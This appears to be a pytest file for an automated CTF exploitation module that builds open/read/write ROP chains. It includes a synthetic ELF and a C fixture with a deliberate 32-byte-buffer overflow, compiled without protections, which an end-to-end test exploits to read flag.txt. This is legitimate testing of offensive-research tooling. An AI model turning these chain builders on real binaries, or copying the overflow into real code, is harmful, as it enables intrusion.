from __future__ import annotations

import ast
import json
import platform
import subprocess
from pathlib import Path

import pytest

from triage_web.autopwn import registry
from triage_web.autopwn.runner import ProcResult
from triage_web.autopwn.strat_rop_syscall import (
    BLOB_SIZE,
    BUF_OFF,
    BUF_SIZE,
    CHAIN_OFF,
    _build_script,
    _find_wrapper,
    _has_raw_syscalls,
    _modes,
    _pivot,
    _qwords,
    _scan_gadgets,
    _stage1,
    _stage2,
    _stage_page,
    solve_rop_syscall,
)

FLAG = "flag{rop_live_88}"

GADGET_BLOB = (
    b"\x5f\xc3\x5e\xc3\x5a\xc3\x58\xc3\x5c\xc3\xc9\xc3\x90\x90\x48\x89\xf8\x48\x89\xfe\x0f\x05\xc3\x90\x90\x31\xc0\xc3"
)


def _synthetic_elf() -> bytes:
    size = 0x300
    raw = bytearray(size)
    raw[0:4] = b"\x7fELF"
    raw[4] = 2
    raw[0x12:0x14] = (62).to_bytes(2, "little")
    raw[0x20:0x28] = (0x40).to_bytes(8, "little")
    raw[0x36:0x38] = (0x38).to_bytes(2, "little")
    raw[0x38:0x3A] = (2).to_bytes(2, "little")

    def phdr(ptype: int, flags: int, off: int, vaddr: int, filesz: int, memsz: int) -> bytes:
        return (
            ptype.to_bytes(4, "little")
            + flags.to_bytes(4, "little")
            + off.to_bytes(8, "little")
            + vaddr.to_bytes(8, "little")
            + vaddr.to_bytes(8, "little")
            + filesz.to_bytes(8, "little")
            + memsz.to_bytes(8, "little")
            + (0x1000).to_bytes(8, "little")
        )

    raw[0x40:0x78] = phdr(1, 5, 0x100, 0x401000, len(GADGET_BLOB), len(GADGET_BLOB))
    raw[0x78:0xB0] = phdr(1, 6, 0x200, 0x402000, 0x10, 0x40)
    raw[0x100 : 0x100 + len(GADGET_BLOB)] = GADGET_BLOB
    return bytes(raw)


def _write_elf(tmp_path: Path, raw: bytes, name: str = "fix") -> Path:
    target = tmp_path / name
    target.write_bytes(raw)
    return target


def _view(target: Path, **overrides: object) -> registry.StaticView:
    fields: dict = {
        "path": str(target),
        "fmt": "ELF",
        "arch": "x86_64",
        "bits": 64,
        "imports": frozenset(),
        "func_names": frozenset(),
        "strings_lc": "",
        "wins": (),
        "smc_reason": None,
        "gnu_stack": "rw",
    }
    fields.update(overrides)
    return registry.StaticView(**fields)


def test_scan_gadgets_maps_synthetic_bytes_through_pt_load():
    raw = _synthetic_elf()
    gad = _scan_gadgets(raw)
    assert gad["pop_rdi"] == 0x401000
    assert gad["pop_rsi"] == 0x401002
    assert gad["pop_rdx"] == 0x401004
    assert gad["pop_rax"] == 0x401006
    assert gad["pop_rsp"] == 0x401008
    assert gad["leave"] == 0x40100A
    assert gad["syscall_ret"] == 0x401014
    assert gad["syscall"] == 0x401014
    assert _find_wrapper(raw) == 0x40100E


def test_scan_gadgets_ignores_non_exec_segments():
    raw = bytearray(_synthetic_elf())
    raw[0x200:0x206] = b"\x0f\x05\x5f\xc3"
    gad = _scan_gadgets(bytes(raw))
    assert gad["syscall_ret"] == 0x401014
    assert gad["pop_rdi"] == 0x401000


def test_qwords_wrapper_layout_orders_open_read_write_exit():
    gad = _scan_gadgets(_synthetic_elf())
    gad["wrap"] = 0x40100E
    bss1 = 0x402D40
    q = _qwords("wrap", gad, bss1)
    assert q[0:7] == [gad["pop_rdi"], 2, gad["pop_rsi"], bss1, gad["pop_rdx"], 0, gad["wrap"]]
    buf = bss1 + BUF_OFF
    assert q[7:14] == [gad["pop_rdi"], 0, gad["pop_rsi"], 3, gad["pop_rdx"], buf, gad["wrap"]]
    assert q[14:21] == [gad["pop_rdi"], 1, gad["pop_rsi"], 1, gad["pop_rdx"], buf, gad["wrap"]]
    assert q[21:28] == [gad["pop_rdi"], 0, gad["pop_rsi"], 4, gad["pop_rdx"], buf, gad["wrap"]]
    assert q[28:35] == [gad["pop_rdi"], 1, gad["pop_rsi"], 1, gad["pop_rdx"], buf, gad["wrap"]]
    assert q[35:40] == [gad["pop_rdi"], 60, gad["pop_rsi"], 0, gad["wrap"]]
    assert len(q) == 40


def test_qwords_exact_layout_uses_rax_numbered_syscalls():
    gad = _scan_gadgets(_synthetic_elf())
    bss1 = 0x402D40
    q = _qwords("exact", gad, bss1)
    buf = bss1 + BUF_OFF
    assert q[0:9] == [
        gad["pop_rax"],
        2,
        gad["pop_rdi"],
        bss1,
        gad["pop_rsi"],
        0,
        gad["pop_rdx"],
        0,
        gad["syscall_ret"],
    ]
    assert q[9:18] == [
        gad["pop_rax"],
        0,
        gad["pop_rdi"],
        3,
        gad["pop_rsi"],
        buf,
        gad["pop_rdx"],
        BUF_SIZE,
        gad["syscall_ret"],
    ]
    assert q[-5:] == [gad["pop_rax"], 60, gad["pop_rdi"], 0, gad["syscall_ret"]]


def test_stage2_blob_places_fname_then_chain_with_exact_size():
    gad = _scan_gadgets(_synthetic_elf())
    gad["wrap"] = 0x40100E
    bss1 = 0x402D40
    blob = _stage2("wrap", gad, "flag.txt", bss1)
    assert len(blob) == BLOB_SIZE
    assert blob[:8] == b"flag.txt"
    assert blob[8:CHAIN_OFF] == b"\x00" * (CHAIN_OFF - 8)
    q = _qwords("wrap", gad, bss1)
    assert blob[CHAIN_OFF : CHAIN_OFF + 8 * len(q)] == b"".join(v.to_bytes(8, "little") for v in q)
    assert blob[BUF_OFF:] == b"\x00" * BUF_SIZE


def test_stage1_leave_pivot_parks_rbp_below_the_pivoted_chain():
    gad = _scan_gadgets(_synthetic_elf())
    gad["wrap"] = 0x40100E
    del gad["pop_rsp"]
    bss1 = 0x402D40
    payload = _stage1("wrap", gad, 48, bss1)
    chain = bss1 + CHAIN_OFF
    assert len(payload) == 48 - 8 + 8 + 8 * 8
    assert payload[40:48] == (chain - 8).to_bytes(8, "little")
    assert payload[48:56] == gad["pop_rdi"].to_bytes(8, "little")
    assert payload[-8:] == gad["leave"].to_bytes(8, "little")


def test_stage1_pop_rsp_pivot_lands_rsp_on_the_chain():
    gad = _scan_gadgets(_synthetic_elf())
    bss1 = 0x402D40
    payload = _stage1("exact", gad, 48, bss1)
    chain = bss1 + CHAIN_OFF
    assert payload[40:48] == b"\x00" * 8
    assert payload[-16:] == gad["pop_rsp"].to_bytes(8, "little") + chain.to_bytes(8, "little")


def test_stage_page_uses_the_rw_page_tail():
    raw = _synthetic_elf()
    from triage_web.autopwn.strat_smc import _phdrs

    assert _stage_page(_phdrs(raw)) == 0x403000 - BLOB_SIZE


def test_modes_and_pivot_selection():
    gad = _scan_gadgets(_synthetic_elf())
    gad["wrap"] = 0x40100D
    assert _modes(gad) == ["exact", "wrap"]
    assert _pivot(gad) == "pop_rsp"
    wrap_only = {k: v for k, v in gad.items() if k != "pop_rax"}
    assert _modes(wrap_only) == ["wrap"]
    no_pivot = {k: v for k, v in gad.items() if k not in ("pop_rsp", "leave")}
    assert _pivot(no_pivot) is None


def test_score_gates_a_syscall_elf_in(tmp_path):
    target = _write_elf(tmp_path, _synthetic_elf())
    score = registry._score_rop_syscall(_view(target))
    assert score == (77, "raw syscall instructions with no libc imports; build an open/read/write ROP chain")


def test_score_rejects_benign_and_rwx_views(tmp_path):
    benign = bytearray(_synthetic_elf())
    benign[0x100 + GADGET_BLOB.index(b"\x0f\x05") : 0x100 + GADGET_BLOB.index(b"\x0f\x05") + 2] = b"\x90\x90"
    target = _write_elf(tmp_path, bytes(benign))
    assert _has_raw_syscalls(str(target)) is False
    assert registry._score_rop_syscall(_view(target)) is None
    syscall_target = _write_elf(tmp_path, _synthetic_elf(), "sysfix")
    assert registry._score_rop_syscall(_view(syscall_target, gnu_stack="rwx")) is None
    assert registry._score_rop_syscall(_view(syscall_target, gnu_stack="")) is None
    assert registry._score_rop_syscall(_view(syscall_target, strings_lc="enter the password")) is None
    assert registry._score_rop_syscall(_view(syscall_target, imports=frozenset({"read"}))) is None
    assert registry._score_rop_syscall(_view(syscall_target, fmt="PE")) is None


def test_has_raw_syscalls_rejects_missing_files(tmp_path):
    assert _has_raw_syscalls(str(tmp_path / "missing")) is False


def test_build_script_renders_valid_python_with_pinned_literals():
    gad = _scan_gadgets(_synthetic_elf())
    gad["wrap"] = 0x40100E
    script = _build_script("/mnt/c/x/fix", "/mnt/c/x", r"flag\{", 0x402D40, gad, ["wrap"], 60.0)
    ast.parse(script)
    assert "EXE = '/mnt/c/x/fix'" in script
    assert "GADGETS = " in script
    assert "0x402d40" in script
    assert "RSC-HIT" in script


def test_solve_write_back_reports_flag_and_chain_dump(monkeypatch, tmp_path):
    target = _write_elf(tmp_path, _synthetic_elf())
    hit = json.dumps({"mode": "wrap", "fname": "flag.txt", "offset": 48, "flag": FLAG})
    stdout = b"prompt\n" + f"RSC-HIT {hit}\n".encode()
    full_gad = _scan_gadgets(_synthetic_elf())
    gad_rdi = full_gad["pop_rdi"]
    gad_rsp = full_gad["pop_rsp"]

    def fake_run_script(src: str, **kwargs: object) -> ProcResult:
        assert "/fix" in src
        assert kwargs.get("timeout") == 90.0
        return ProcResult(returncode=0, stdout=stdout, stderr=b"", timed_out=False, seconds=1.0, cmd="fake")

    monkeypatch.setattr("triage_web.autopwn.strat_rop_syscall.run_script", fake_run_script)
    r = solve_rop_syscall(str(target), timeout=90.0)
    assert r.ok is True
    assert r.flag == FLAG
    assert r.gadgets["wrap"] == 0x40100E
    assert Path(r.chain_path).is_file()
    dumped = json.loads(Path(r.chain_path).read_text())
    assert dumped["mode"] == "wrap"
    assert dumped["offset"] == 48
    stage1 = bytes.fromhex(dumped["stage1_hex"])
    chain = 0x402D40 + CHAIN_OFF
    assert stage1[40:48] == b"\x00" * 8
    assert stage1[48:56] == gad_rdi.to_bytes(8, "little")
    assert stage1[-16:] == gad_rsp.to_bytes(8, "little") + chain.to_bytes(8, "little")
    assert bytes.fromhex(dumped["blob_hex"])[:8] == b"flag.txt"


def test_solve_reports_benign_reason(monkeypatch, tmp_path):
    target = _write_elf(tmp_path, b"MZnot-an-elf")
    r = solve_rop_syscall(str(target))
    assert r.ok is False
    assert r.reason == "not an ELF target"


FIXTURE_C = r"""
static char fname[16];
static const char msg1[] = "emergency line, who do you call?\n> ";
static const char msg2[] = "describe it\n> ";

__attribute__((naked)) long syswrap(long n, long a, long b, long c) {
    __asm__ volatile(
        "movq %rdi, %rax\n\t"
        "movq %rsi, %rdi\n\t"
        "movq %rdx, %rsi\n\t"
        "movq %rcx, %rdx\n\t"
        "syscall\n\t"
        "ret\n\t"
    );
}

__attribute__((naked)) void g_pop_rdi(void) { __asm__ volatile("popq %rdi\n\tret"); }
__attribute__((naked)) void g_pop_rsi(void) { __asm__ volatile("popq %rsi\n\tret"); }
__attribute__((naked)) void g_pop_rdx(void) { __asm__ volatile("popq %rdx\n\tret"); }
__attribute__((naked)) void g_leave(void) { __asm__ volatile("leave\n\tret"); }

void main_(void) {
    char buf[32];
    syswrap(1, 1, (long)msg1, (long)sizeof(msg1) - 1);
    syswrap(0, 0, (long)fname, 8);
    syswrap(1, 1, (long)msg2, (long)sizeof(msg2) - 1);
    syswrap(0, 0, (long)buf, 128);
}

__attribute__((noreturn)) void _start(void) {
    __asm__ volatile(
        "xorq %rbp, %rbp\n\t"
        "call main_\n\t"
        "movq $60, %rax\n\t"
        "xorq %rdi, %rdi\n\t"
        "syscall\n\t"
        "hlt\n\t"
    );
}
"""

_GCC: bool | None = None


def _gcc_available() -> bool:
    global _GCC
    if _GCC is None:
        try:
            res = subprocess.run(["gcc", "--version"], capture_output=True, timeout=15)
            _GCC = res.returncode == 0
        except OSError:
            _GCC = False
    return _GCC


@pytest.mark.skipif(platform.system() != "Linux" or not _gcc_available(), reason="gcc unavailable")
def test_live_fixture_recovers_flag_end_to_end(tmp_path):
    src = tmp_path / "ropfix.c"
    src.write_text(FIXTURE_C, encoding="utf-8")
    out = tmp_path / "ropfix_g"
    res = subprocess.run(
        [
            "gcc",
            "-O0",
            "-no-pie",
            "-nostdlib",
            "-fno-stack-protector",
            "-fcf-protection=none",
            "-s",
            "-o",
            str(out),
            str(src),
        ],
        cwd=tmp_path,
        capture_output=True,
        timeout=120,
    )
    assert res.returncode == 0, res.stderr.decode("utf-8", "replace")
    (tmp_path / "flag.txt").write_text(FLAG + "\n", encoding="utf-8")

    score = registry._score_rop_syscall(_view(out))
    assert score is not None and score[0] == 77

    r = solve_rop_syscall(str(out), timeout=120.0)
    assert r.ok, r.reason
    assert r.flag == FLAG
    assert r.chain_path
